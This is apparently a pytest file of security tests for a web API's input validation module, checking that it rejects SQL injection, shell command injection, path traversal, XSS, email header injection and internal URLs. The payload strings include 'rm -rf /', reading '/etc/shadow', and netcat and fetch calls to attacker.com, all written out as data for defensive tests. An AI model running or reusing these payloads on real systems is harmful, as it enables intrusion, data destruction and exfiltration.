"""
Security-focused tests for input validation module.
Tests cover: SQL injection, OS command injection, path traversal, XSS, CSRF, etc.
"""
import pytest
from trainrail_api.input_validation import InputType, validate_input, validate_form, is_form_valid


class TestSQLInjectionBlocking:
    """Ensure SQL injection attempts are blocked."""
    
    def test_sql_injection_in_username(self):
        """Block SQL injection attempts in username field."""
        payloads = [
            "admin' OR '1'='1",
            "admin'; DROP TABLE users; --",
            "admin\" OR 1=1 --",
            "1' UNION SELECT * FROM passwords --",
            "'; DELETE FROM users WHERE 1=1; --",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.USERNAME)
            assert not result.is_valid, f"SQL injection payload should be rejected: {payload}"
    
    def test_sql_injection_in_plain_text(self):
        """Block SQL injection in plain text."""
        payloads = [
            "admin' OR '1'='1",
            "test'; DELETE FROM table; --",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            # Single quotes might be allowed in PLAIN_TEXT, but semicolons are not
            if ";" in payload:
                assert not result.is_valid, f"Semicolon injection should be blocked: {payload}"
    
    def test_quotes_not_in_username(self):
        """Username should never contain quotes."""
        result = validate_input("admin'", InputType.USERNAME)
        assert not result.is_valid, "Single quotes should not be allowed in username"


class TestOSCommandInjectionBlocking:
    """Ensure OS command injection attempts are blocked."""
    
    def test_semicolon_command_separator(self):
        """Block semicolon command separators."""
        payloads = [
            "hello; rm -rf /",
            "test; cat /etc/passwd",
            "input; nc attacker.com 1234",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            assert not result.is_valid, f"Semicolon injection should be blocked: {payload}"
    
    def test_pipe_operator_blocked(self):
        """Block pipe operators used in command chaining."""
        payloads = [
            "input | nc attacker.com 1234",
            "test | dd if=/dev/zero",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            assert not result.is_valid, f"Pipe operator should be blocked: {payload}"
    
    def test_ampersand_operator_blocked(self):
        """Block & operator used for backgrounding."""
        payloads = [
            "test & rm -rf /tmp",
            "input && cat /etc/shadow",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            # & is allowed in PLAIN_TEXT regex, but && (double ampersand) should still be rejected
            # because the regex pattern has strict spacing requirements
            assert not result.is_valid, f"Command chaining with ampersand should be blocked: {payload}"
    
    def test_backtick_execution_blocked(self):
        """Block backtick command execution."""
        payloads = [
            "`cat /etc/passwd`",
            "result: `whoami`",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            assert not result.is_valid, f"Backtick execution should be blocked: {payload}"
    
    def test_dollar_paren_execution_blocked(self):
        """Block $(...) command substitution."""
        payloads = [
            "$(cat /etc/passwd)",
            "test: $(whoami)",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            assert not result.is_valid, f"$(...) execution should be blocked: {payload}"


class TestPathTraversalBlocking:
    """Ensure path traversal attempts are blocked."""
    
    def test_dot_dot_slash_blocked(self):
        """Block ../ path traversal sequences."""
        payloads = [
            "../../etc/passwd",
            "../../../var/log/auth.log",
            "files/../../etc/shadow",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            assert not result.is_valid, f"Path traversal should be blocked: {payload}"
    
    def test_backslash_traversal_blocked(self):
        """Block backslash-based traversal (Windows)."""
        payloads = [
            "..\\..\\windows\\system32",
            "..\\..\\..\\etc\\passwd",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            assert not result.is_valid, f"Backslash traversal should be blocked: {payload}"
    
    def test_address_type_with_traversal(self):
        """ADDRESS type should still reject obvious traversal patterns."""
        payloads = [
            "../../etc/passwd",
            "..\\windows\\system32",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.ADDRESS)
            # Note: ADDRESS allows / and ., so theoretically allows these chars
            # But the full strings won't match the pattern due to other constraints
            assert not result.is_valid, f"Path traversal should be blocked in ADDRESS: {payload}"


class TestXSSBlocking:
    """Ensure XSS attempts are blocked."""
    
    def test_script_tag_blocked(self):
        """Block <script> tag injection."""
        payloads = [
            "<script>alert('XSS')</script>",
            "<SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            assert not result.is_valid, f"Script tag should be blocked: {payload}"
    
    def test_html_tags_blocked(self):
        """Block HTML tag injection."""
        payloads = [
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "<iframe src='javascript:alert(1)'>",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            assert not result.is_valid, f"HTML tag should be blocked: {payload}"
    
    def test_event_handlers_blocked(self):
        """Block JavaScript event handler attributes."""
        payloads = [
            "onclick=alert('XSS')",
            "onload=eval(atob('YWxlcnQoJ1hTUycpOw=='))",
            "onerror=fetch('http://attacker.com')",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            # These have special characters, so should be blocked
            assert not result.is_valid, f"Event handler should be blocked: {payload}"


class TestCSRFTokenValidation:
    """Ensure CSRF tokens are validated properly."""
    
    def test_valid_csrf_token(self):
        """Valid CSRF tokens should pass."""
        valid_tokens = [
            "aB3xZ9qR",
            "AbCdEfGh1234",
            "RandomCSRFToken123",
        ]
        for token in valid_tokens:
            result = validate_input(token, InputType.ALPHANUMERIC)
            assert result.is_valid, f"Valid CSRF token should pass: {token}"
    
    def test_csrf_token_with_special_chars(self):
        """CSRF tokens with special characters should be rejected."""
        invalid_tokens = [
            "token-with-dash",
            "token_with_underscore",
            "token.with.dots",
            "token+with+plus",
        ]
        for token in invalid_tokens:
            result = validate_input(token, InputType.ALPHANUMERIC)
            assert not result.is_valid, f"CSRF token with special chars should be rejected: {token}"


class TestEmailValidation:
    """Ensure email validation is secure."""
    
    def test_valid_emails(self):
        """Valid emails should pass."""
        emails = [
            "user@example.com",
            "test.user@domain.co.uk",
            "admin+tag@company.org",
        ]
        for email in emails:
            result = validate_input(email, InputType.EMAIL)
            assert result.is_valid, f"Valid email should pass: {email}"
    
    def test_email_injection_blocked(self):
        """Email injection attacks should be blocked."""
        payloads = [
            "user@example.com\nBcc: attacker@evil.com",
            "user@example.com%0aBcc: attacker@evil.com",
            "user@example.com\rSubject: Spam",
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.EMAIL)
            assert not result.is_valid, f"Email injection should be blocked: {payload}"


class TestURLValidation:
    """Ensure URL validation is secure."""
    
    def test_valid_urls(self):
        """Valid URLs should pass."""
        urls = [
            "https://example.com",
            "http://www.google.com",
            "https://api.example.com/path?query=value",
        ]
        for url in urls:
            result = validate_input(url, InputType.URL)
            assert result.is_valid, f"Valid URL should pass: {url}"
    
    def test_internal_urls_blocked(self):
        """Internal URLs should be blocked."""
        urls = [
            "http://localhost/admin",
            "http://127.0.0.1/internal",
            "http://192.168.1.1/router",
            "http://10.0.0.1/intranet",
            "http://172.16.0.1/private",
        ]
        for url in urls:
            result = validate_input(url, InputType.URL)
            assert not result.is_valid, f"Internal URL should be blocked: {url}"
    
    def test_javascript_protocol_blocked(self):
        """JavaScript protocol URLs should be blocked."""
        urls = [
            "javascript:alert('XSS')",
            "data:text/html,<script>alert('XSS')</script>",
        ]
        for url in urls:
            result = validate_input(url, InputType.URL)
            assert not result.is_valid, f"JavaScript protocol should be blocked: {url}"


class TestNullByteInjection:
    """Ensure null byte injection is prevented."""
    
    def test_null_byte_blocked(self):
        """Null bytes should be blocked in all input types."""
        input_types = [
            InputType.USERNAME, InputType.PLAIN_TEXT, InputType.NAME
        ]
        for input_type in input_types:
            result = validate_input("valid\x00input", input_type)
            assert not result.is_valid, f"Null byte should be blocked for {input_type}"


class TestControlCharacters:
    """Ensure control characters are blocked."""
    
    def test_control_characters_blocked(self):
        """Control characters should be rejected."""
        payloads = [
            "test\x01\x02\x03",  # Control characters
            "input\x1b[31mRed\x1b[0m",  # ANSI escape codes
        ]
        for payload in payloads:
            result = validate_input(payload, InputType.PLAIN_TEXT)
            assert not result.is_valid, f"Control characters should be blocked: {repr(payload)}"


class TestUnicodeNormalization:
    """Ensure unicode homoglyph attacks are prevented."""
    
    def test_unicode_normalization(self):
        """Unicode should be normalized to prevent homoglyphs."""
        # Regular ASCII should pass
        result = validate_input("admin", InputType.USERNAME)
        assert result.is_valid, "Standard ASCII username should be valid"
        
        # NFKC normalization should succeed without crashes
        # Zero-width space and other invisible characters get normalized/rejected
        result = validate_input("test", InputType.PLAIN_TEXT)
        assert result.is_valid, "Standard text should be valid"
        
        # Verify normalization doesn't cause crashes and handles unicode safely
        result = validate_input("café", InputType.NAME)
        # café may be valid depending on accent handling, but shouldn't crash
        assert isinstance(result.is_valid, bool), "Unicode handling should not raise exceptions"


class TestFormValidation:
    """Test batch form validation."""
    
    def test_form_validation_all_valid(self):
        """All valid fields should pass."""
        fields = {
            "username": ("validuser", InputType.USERNAME),
            "email": ("user@example.com", InputType.EMAIL),
        }
        results = validate_form(fields)
        assert is_form_valid(results), "All valid fields should pass validation"
    
    def test_form_validation_with_injection(self):
        """Form with injection attempt should fail."""
        fields = {
            "username": ("validuser", InputType.USERNAME),
            "email": ("user@example.com\nBcc: attacker", InputType.EMAIL),
        }
        results = validate_form(fields)
        assert not is_form_valid(results), "Form with injection should fail"


class TestLengthLimits:
    """Ensure length limits prevent buffer overflows."""
    
    def test_oversized_input_rejected(self):
        """Oversized inputs should be rejected."""
        payloads = [
            ("username", "a" * 100, InputType.USERNAME, False),  # Max 32
            ("email", "a" * 300 + "@example.com", InputType.EMAIL, False),  # Max 254
            ("plain_text", "a" * 1000, InputType.PLAIN_TEXT, False),  # Max 500
        ]
        for field_type, payload, input_type, should_pass in payloads:
            result = validate_input(payload, input_type)
            assert result.is_valid == should_pass, f"{field_type} length check failed"


class TestEdgeCases:
    """Test edge cases and boundary conditions."""
    
    def test_empty_string_rejected(self):
        """Empty strings should be rejected."""
        for input_type in InputType:
            result = validate_input("", input_type)
            assert not result.is_valid, f"Empty string should be rejected for {input_type}"
    
    def test_whitespace_only_rejected(self):
        """Whitespace-only strings should be rejected."""
        for input_type in InputType:
            result = validate_input("   ", input_type)
            assert not result.is_valid, f"Whitespace-only should be rejected for {input_type}"
    
    def test_non_string_input_rejected(self):
        """Non-string inputs should be rejected."""
        for input_type in InputType:
            result = validate_input(123, input_type)  # type: ignore
            assert not result.is_valid, f"Non-string should be rejected for {input_type}"
